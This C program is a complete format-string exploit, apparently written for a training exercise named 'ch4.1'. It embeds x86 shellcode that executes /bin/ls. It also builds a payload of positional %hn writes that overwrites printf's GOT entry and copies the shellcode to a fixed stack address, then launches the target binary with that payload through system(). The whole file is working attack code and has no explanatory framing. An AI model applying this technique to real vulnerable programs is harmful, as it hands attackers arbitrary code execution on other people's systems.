#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int safe_strcat( char *dest, char *src, unsigned dest_len )
{
    if( ( dest == NULL ) || ( src == NULL ) )
        return 0;

    if( strlen( src ) + strlen( dest ) + 10 >= dest_len )
        return 0;

    strcat( dest, src );
    return 1;
}

int err( char *msg )
{
    printf( "%s\n", msg );
    return 1;
}

int main( int argc, char *argv[] )
{
    char *shellcode = "\xeb\x11\x5b\x31\xc0\x88\x43\x07\x5f\x50\x53\x31\xd2\x89\xe1\xb0\x0b\xcd\x80\xe8\xea\xff\xff\xff\x2f\x62\x69\x6e\x2f\x6c\x73\x41";
    unsigned int printf_got = 0x0807216c;
    unsigned int shellcode_addr = 0xffffc88c;
    unsigned int param_num = 266;

    unsigned int addresses[64];
    unsigned short values[64];

    char buff[4096] = "";
    int buff_size = 4096;
    char tmp[4096] = "";
int i, j;
    int a[4];
    int num_addresses;
    int num_so_far = 6;
    int num_to_print;
    int num_so_far_mod;

    unsigned int addr;
    unsigned short s;

    /*
     * Two writes put shellcode_addr into printf@GOT.
     * The remaining writes put the shellcode at shellcode_addr.
     */
    num_addresses = 2 + ( strlen( shellcode ) / 2 )
                      + ( strlen( shellcode ) % 2 );

    addresses[0] = printf_got;
    values[0] = shellcode_addr & 0xffff;

    addresses[1] = printf_got + 2;
    values[1] = ( shellcode_addr >> 16 ) & 0xffff;

    for( i = 2; i < num_addresses; i++ )
    {
        addresses[i] = shellcode_addr + ( ( i - 2 ) * 2 );

        values[i] = ( unsigned char )shellcode[( i - 2 ) * 2];
        values[i] |= ( unsigned char )shellcode[( ( i - 2 ) * 2 ) + 1] << 8;
    }

    /*
     * Put every destination address at the beginning of the input.
     * These become positional arguments 266, 267, 268, and so on.
     */
    for( i = 0; i < num_addresses; i++ )
{
    addr = addresses[i];

    a[0] = addr & 0xff;
    a[1] = ( addr & 0xff00 ) >> 8;
    a[2] = ( addr & 0xff0000 ) >> 16;
    a[3] = ( addr ) >> 24;

    for( j = 0; j < 4; j++ )
    {
        sprintf( tmp, "\\x%.02x", a[j] );

        if( !safe_strcat( buff, tmp, buff_size ) )
            return err( "Oops. Buffer too small." );

        if( a[j] == 0xff )
        {
            if( !safe_strcat( buff, "\\xff", buff_size ) )
                return err( "Oops. Buffer too small." );
        }
    }

    num_so_far += 4;
}

    /*
     * First two writes:
     *
     *     printf@GOT = 0xffffc88c
     *
     * Remaining writes:
     *
     *     0xffffc88c = shellcode
     */
    for( i = 0; i < num_addresses; i++ )
    {
        s = values[i];

        num_so_far_mod = num_so_far & 0xffff;
        num_to_print = 0;

        if( num_so_far_mod < s )
            num_to_print = s - num_so_far_mod;
        else if( num_so_far_mod > s )
            num_to_print = 0x10000 - ( num_so_far_mod - s );

        num_so_far += num_to_print;

        if( num_to_print > 0 )
        {
            sprintf( tmp, "%%%dx", num_to_print );

            if( !safe_strcat( buff, tmp, buff_size ) )
                return err( "Buffer too small." );
        }

        sprintf( tmp, "%%%d$hn", param_num );

        if( !safe_strcat( buff, tmp, buff_size ) )
            return err( "Buffer too small." );

        param_num++;
    }

    printf( "%s\n", buff );

    sprintf( tmp, "./ch4.1 localhost $'%s' 1\n", buff );
    system( tmp );

    return 0;
}